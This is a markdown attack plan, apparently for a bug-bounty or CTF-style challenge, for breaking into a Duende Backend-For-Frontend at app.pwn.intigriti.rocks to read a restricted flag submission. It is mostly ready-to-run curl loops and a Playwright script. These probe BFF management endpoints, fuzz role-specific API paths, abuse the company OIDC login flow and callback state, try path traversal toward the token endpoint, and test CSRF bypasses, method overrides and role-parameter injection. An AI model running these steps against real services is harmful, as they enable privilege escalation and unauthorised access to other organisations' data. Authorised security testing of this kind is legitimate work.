# Pass 38 — Creative BFF Exploitation (The Insider Is the Proxy)

The BFF (Backend-For-Frontend) at app.pwn is a Duende BFF. It has the client_secret. It stores access tokens server-side. It proxies ALL API calls and attaches tokens. It has BOTH researcher and company auth flows. The BFF is not just a proxy — it's the privilege escalation vector.

Same rules: rate >=2.5s, `X-Intigriti-Username: treyky`, flag string -> local scratch only.

---

## KEY INSIGHT: Why Previous Attempts Failed

The VM tried `/bff/token` and got SPA HTML. That's because **Duende BFF management endpoints require the `X-CSRF: 1` header** (anti-forgery). Without it, CloudFront or the BFF itself returns the SPA shell. With it, you get the actual BFF response.

Also: the VM hit `/api/agents/sessions` → 401. That's not 403 (forbidden). 401 = authentication missing. The BFF might not proxy that path with tokens, or the anti-forgery header was missing. Try again with proper headers.

---

## PHASE 1: BFF MANAGEMENT ENDPOINTS (Quick wins, do first)

The Duende BFF exposes management endpoints. ALL require the `X-CSRF: 1` header + session cookie.

```bash
COOKIE="__Host-Intigriti.Web.Researcher=YOUR_COOKIE_VALUE"
CSRF="__Host-Intigriti.CsrfToken.Researcher=YOUR_CSRF_VALUE"

# 1. /bff/user — Returns current user's claims, roles, scopes
# This is THE most important call. It tells us EXACTLY what the backend sees.
curl -s -H "X-Intigriti-Username: treyky" \
  -H "X-CSRF: 1" \
  -H "Cookie: ${COOKIE}; ${CSRF}" \
  "https://app.pwn.intigriti.rocks/bff/user" | jq .

sleep 3

# 2. /bff/login — Management login endpoint (may reveal available auth schemes)
curl -s -H "X-Intigriti-Username: treyky" \
  -H "X-CSRF: 1" \
  -H "Cookie: ${COOKIE}; ${CSRF}" \
  "https://app.pwn.intigriti.rocks/bff/login"

sleep 3

# 3. /bff/logout — Management logout endpoint
curl -s -o /dev/null -w "%{http_code}" \
  -H "X-Intigriti-Username: treyky" \
  -H "X-CSRF: 1" \
  -H "Cookie: ${COOKIE}; ${CSRF}" \
  "https://app.pwn.intigriti.rocks/bff/logout"

sleep 3

# 4. /bff/diagnostics — If it exists, leaks internal config
curl -s -H "X-Intigriti-Username: treyky" \
  -H "X-CSRF: 1" \
  -H "Cookie: ${COOKIE}; ${CSRF}" \
  "https://app.pwn.intigriti.rocks/bff/diagnostics"

sleep 3

# 5. /bff/backchannel — Backchannel logout handler
curl -s -o /dev/null -w "%{http_code}" \
  -H "X-Intigriti-Username: treyky" \
  -H "X-CSRF: 1" \
  -H "Cookie: ${COOKIE}; ${CSRF}" \
  "https://app.pwn.intigriti.rocks/bff/backchannel"

sleep 3

# 6. /bff/silent-login — Silent token renewal
curl -s -H "X-Intigriti-Username: treyky" \
  -H "X-CSRF: 1" \
  -H "Cookie: ${COOKIE}; ${CSRF}" \
  "https://app.pwn.intigriti.rocks/bff/silent-login"
```

**What /bff/user returns**: An array of claims like:
```json
[
  {"type": "sub", "value": "..."},
  {"type": "name", "value": "treyky"},
  {"type": "role", "value": "researcher"},
  {"type": "scope", "value": "openid researcher_external_api"},
  ...
]
```

This tells us: the EXACT claim name for role, the EXACT scopes we have, what claims are present. This is the blueprint for privilege escalation.

---

## PHASE 2: RETRY API CALLS WITH PROPER BFF HEADERS

The VM's 401 on agents might have been a missing anti-forgery header. Duende BFF checks `X-CSRF: 1` on ALL management and local API endpoints. Without it, you get 401 even with a valid cookie.

```bash
# Agents API — retry with X-CSRF header
curl -s -H "X-Intigriti-Username: treyky" \
  -H "X-CSRF: 1" \
  -H "Cookie: ${COOKIE}; ${CSRF}" \
  "https://app.pwn.intigriti.rocks/api/agents/sessions" | head -c 2000

sleep 3

# AI endpoints — retry with X-CSRF header
for path in \
  /api/ai/triage \
  /api/ai/summarize \
  /api/ai/classify \
  /api/ai/submissions \
  /api/ai/agents \
  ; do
  echo "=== $path ==="
  curl -s -o /dev/null -w "%{http_code} %{size_download}" \
    -H "X-Intigriti-Username: treyky" \
    -H "X-CSRF: 1" \
    -H "Cookie: ${COOKIE}; ${CSRF}" \
    "https://app.pwn.intigriti.rocks${path}"
  sleep 2.5
done
```

---

## PHASE 3: BFF PROXY ROLE-PATH FUZZING (Creative)

The BFF proxies `/api/*` and adds the access token. The backend has role-specific paths. Try paths that might have different authorization rules.

```bash
TARGET="FLAGPROJECT-MSH5B19R"

# The backend likely has role-specific route prefixes
for prefix in \
  "/api/core/company/submissions/${TARGET}" \
  "/api/core/triage/submissions/${TARGET}" \
  "/api/core/admin/submissions/${TARGET}" \
  "/api/core/internal/submissions/${TARGET}" \
  "/api/core/platform/submissions/${TARGET}" \
  "/api/core/public/submissions/${TARGET}" \
  "/api/core/submissions/${TARGET}" \
  "/api/submissions/${TARGET}" \
  "/api/v1/submissions/${TARGET}" \
  "/api/v2/submissions/${TARGET}" \
  "/api/core/researcher/submissions/${TARGET}/details" \
  "/api/core/researcher/submissions/${TARGET}/content" \
  "/api/core/researcher/submissions/${TARGET}/poc" \
  ; do
  echo "=== ${prefix} ==="
  RESP=$(curl -s -o /dev/null -w "%{http_code} %{size_download}" \
    -H "X-Intigriti-Username: treyky" \
    -H "X-CSRF: 1" \
    -H "Cookie: ${COOKIE}; ${CSRF}" \
    "https://app.pwn.intigriti.rocks${prefix}")
  echo "$RESP"
  sleep 2.5
done
```

**What to watch for**: Any path that returns something OTHER THAN 403 or 404. A 200 means we found an unprotected route. A 401 means different auth is needed. A different-sized 403 might leak info.

---

## PHASE 4: COMPANY AUTH FLOW (The main event)

The `/auth/company` endpoint starts a PAR-based OIDC flow with COMPANY scopes. The IdP authenticates USERS, not ROLES. If the IdP grants company scopes to any authenticated user (because scopes are per-client, not per-user), completing the flow gives us a company-scoped token.

### 4A. Manual browser approach (most reliable)

1. Open a fresh incognito/private window
2. Navigate to `https://app.pwn.intigriti.rocks/auth/company`
3. It redirects through the IdP — log in with your researcher credentials
4. Watch what happens:
   - If it completes successfully → you have a `__Host-Intigriti.Web.Company` cookie
   - If it errors → the error message tells us what's blocked (scope rejection, role check, etc.)
5. With company cookie, immediately try:
   ```
   GET /api/core/company/submissions/FLAGPROJECT-MSH5B19R
   ```

### 4B. Playwright automation (if manual isn't possible)

```python
import asyncio
from playwright.async_api import async_playwright

async def company_auth():
    async with async_playwright() as p:
        browser = await p.chromium.launch(headless=True)
        ctx = await browser.new_context()
        page = await ctx.new_page()
        
        # Navigate to company auth
        resp = await page.goto('https://app.pwn.intigriti.rocks/auth/company')
        print(f"Initial: {page.url}")
        
        # Wait for IdP login page
        await page.wait_for_load_state('networkidle')
        print(f"After load: {page.url}")
        
        # If we're on the IdP login page, fill in credentials
        if 'login.pwn' in page.url:
            # Fill email
            email_input = page.locator('input[type="email"], input[name="email"], input[name="username"], #Email, #Username')
            if await email_input.count() > 0:
                await email_input.first.fill('YOUR_EMAIL')
            
            # Fill password
            pass_input = page.locator('input[type="password"], input[name="password"], #Password')
            if await pass_input.count() > 0:
                await pass_input.first.fill('YOUR_PASSWORD')
            
            # Click login button
            btn = page.locator('button[type="submit"], input[type="submit"], .login-btn')
            if await btn.count() > 0:
                await btn.first.click()
            
            await page.wait_for_load_state('networkidle')
            print(f"After login: {page.url}")
        
        # Check cookies
        cookies = await ctx.cookies()
        print("\n=== ALL COOKIES ===")
        for c in cookies:
            print(f"  {c['name']}: {c['value'][:80]}...")
        
        # Look for company cookie
        company_cookie = next((c for c in cookies if 'Company' in c['name']), None)
        researcher_cookie = next((c for c in cookies if 'Researcher' in c['name']), None)
        
        if company_cookie:
            print(f"\n!!! COMPANY COOKIE FOUND: {company_cookie['name']}")
            
            # Try to access the target submission
            resp = await page.evaluate('''async () => {
                const r = await fetch('/api/core/company/submissions/FLAGPROJECT-MSH5B19R', {
                    headers: {'X-CSRF': '1'}
                });
                return {status: r.status, body: await r.text()};
            }''')
            print(f"\nTarget submission: {resp}")
        elif researcher_cookie:
            print("\nGot researcher cookie from company flow — IdP didn't grant company scope")
            # Still try — the researcher token from the company flow might have different scopes
            resp = await page.evaluate('''async () => {
                const r = await fetch('/bff/user', {
                    headers: {'X-CSRF': '1'}
                });
                return {status: r.status, body: await r.text()};
            }''')
            print(f"\n/bff/user claims: {resp}")
        
        await browser.close()

asyncio.run(company_auth())
```

### 4C. The callback manipulation trick (Creative)

If the company auth flow redirects to `/signin-oidc?code=X&state=Y`, intercept it:

1. Start `/auth/company` flow
2. Complete IdP login
3. BEFORE the browser follows the callback redirect, capture the URL
4. The callback has: `code`, `state`, `iss` (maybe `session_state`)
5. Modify the state or add parameters before submitting
6. Or: use the code from the company flow but submit it to a researcher callback

This is a state confusion attack on the BFF.

---

## PHASE 5: BFF VULNERABILITY EXPLOITATION (CVE-based)

### 5A. Static Asset Proxy SSRF (GHSA-6gxg)

If the BFF serves SPA static assets through a proxy, that proxy might follow arbitrary paths.

```bash
# Check if static assets come from the BFF or a CDN
curl -sI "https://app.pwn.intigriti.rocks/main.js" | grep -i 'x-\|server\|via\|location'

# Try path traversal through the static asset proxy
for path in \
  "/../connect/token" \
  "/..%2fconnect%2ftoken" \
  "/%2e%2e/connect/token" \
  "/static/../../../internal" \
  "/assets/../../api/core/admin/submissions/FLAGPROJECT-MSH5B19R" \
  ; do
  echo "=== ${path} ==="
  curl -s -o /dev/null -w "%{http_code} %{size_download}" \
    -H "X-Intigriti-Username: treyky" \
    "https://app.pwn.intigriti.rocks${path}"
  sleep 2.5
done
```

### 5B. Anti-Forgery Bypass for Dynamic Frontends (GHSA-4j63)

Remote APIs configured on a dynamic frontend were proxied with the user's access token but WITHOUT checking X-CSRF: 1 header. If `/api/*` routes include any dynamic frontend configurations, they might be accessible without the CSRF header.

```bash
# Try the target submission WITHOUT the X-CSRF header
# If the BFF has dynamic frontend routes, it proxies with token anyway
curl -s -H "X-Intigriti-Username: treyky" \
  -H "Cookie: ${COOKIE}; ${CSRF}" \
  "https://app.pwn.intigriti.rocks/api/core/researcher/submissions/FLAGPROJECT-MSH5B19R"

sleep 3

# Also try with different HTTP methods
for method in GET POST PUT PATCH OPTIONS HEAD; do
  echo "=== ${method} ==="
  curl -s -X ${method} -o /dev/null -w "%{http_code} %{size_download}" \
    -H "X-Intigriti-Username: treyky" \
    -H "X-CSRF: 1" \
    -H "Cookie: ${COOKIE}; ${CSRF}" \
    "https://app.pwn.intigriti.rocks/api/core/researcher/submissions/FLAGPROJECT-MSH5B19R"
  sleep 2.5
done
```

### 5C. Planted Session Cookie Attack (GHSA-x394)

If YARP routes can set cookies, we can plant a session before sign-in:

```bash
# Check if any proxied API sets cookies
curl -sI -H "X-Intigriti-Username: treyky" \
  -H "X-CSRF: 1" \
  -H "Cookie: ${COOKIE}; ${CSRF}" \
  "https://app.pwn.intigriti.rocks/api/core/researcher/submissions" | grep -i 'set-cookie'
```

---

## PHASE 6: CREATIVE ENDPOINT DISCOVERY

### 6A. GraphQL / Batch / Alternative API Formats

```bash
for path in \
  /api/graphql \
  /api/core/graphql \
  /graphql \
  /api/batch \
  /api/core/batch \
  /api/odata \
  /api/core/odata \
  /api/v2 \
  /api/core/v2 \
  /api/internal \
  /api/core/internal \
  /api/admin \
  /api/core/admin \
  /api/health \
  /api/core/health \
  /api/swagger \
  /api/core/swagger \
  /api/core/swagger/v1/swagger.json \
  ; do
  echo "=== ${path} ==="
  RESP=$(curl -s -o /dev/null -w "%{http_code} %{size_download}" \
    -H "X-Intigriti-Username: treyky" \
    -H "X-CSRF: 1" \
    -H "Cookie: ${COOKIE}; ${CSRF}" \
    "https://app.pwn.intigriti.rocks${path}")
  echo "$RESP"
  sleep 2.5
done
```

### 6B. HTTP Method Override

Some frameworks support method overrides:

```bash
# Try GET with method override headers
curl -s -H "X-Intigriti-Username: treyky" \
  -H "X-CSRF: 1" \
  -H "X-HTTP-Method-Override: GET" \
  -H "Cookie: ${COOKIE}; ${CSRF}" \
  -X POST \
  "https://app.pwn.intigriti.rocks/api/core/researcher/submissions/FLAGPROJECT-MSH5B19R"

sleep 3

# Try with _method parameter
curl -s -H "X-Intigriti-Username: treyky" \
  -H "X-CSRF: 1" \
  -H "Cookie: ${COOKIE}; ${CSRF}" \
  "https://app.pwn.intigriti.rocks/api/core/researcher/submissions/FLAGPROJECT-MSH5B19R?_method=GET&_role=company"
```

### 6C. Parameter Injection on the Submission Endpoint

What if the submission endpoint accepts query parameters that change authorization behavior?

```bash
# Try with role/scope/as parameters
for param in \
  "?as=company" \
  "?role=company" \
  "?view=company" \
  "?context=company" \
  "?scope=core_platform:read" \
  "?include=content" \
  "?expand=pocDescription" \
  "?fields=pocDescription" \
  "?\$expand=content" \
  "?\$select=pocDescription" \
  ; do
  echo "=== ${param} ==="
  curl -s -o /dev/null -w "%{http_code} %{size_download}" \
    -H "X-Intigriti-Username: treyky" \
    -H "X-CSRF: 1" \
    -H "Cookie: ${COOKIE}; ${CSRF}" \
    "https://app.pwn.intigriti.rocks/api/core/researcher/submissions/FLAGPROJECT-MSH5B19R${param}"
  sleep 2.5
done
```

---

## PRIORITY ORDER

1. **Phase 1** — `/bff/user` with X-CSRF: 1 (5 min, reveals claim structure)
2. **Phase 2** — Retry agents with headers (5 min)
3. **Phase 3** — Role-path fuzzing (10 min, could find unprotected route)
4. **Phase 4** — Company auth in browser (15 min, highest probability of success)
5. **Phase 5** — CVE-based BFF exploits (10 min)
6. **Phase 6** — Creative endpoint discovery (10 min)

---

## WHAT WE'RE BETTING ON

The BFF is the last layer between us and the flag. It has the tokens, the secrets, and the proxy. 36 passes proved the front door (researcher endpoints) is locked. The BFF is the SIDE DOOR — it's meant to handle auth for the SPA, but its own attack surface (management endpoints, proxy behavior, auth flow confusion, CVE-class vulnerabilities) hasn't been fully explored.

The company auth flow is the strongest lead: `/auth/company` starts a real OIDC flow with company scopes. If the IdP doesn't restrict scopes by user role (which is common — scope filtering is usually per-client, not per-user), then any authenticated user can get company scopes by going through the company flow. The BFF handles the secret exchange. We just need to complete the login.

## COMMIT PLAN
- Full results to `vm-results/38-bff-creative.md`
- Flag string → local scratch ONLY
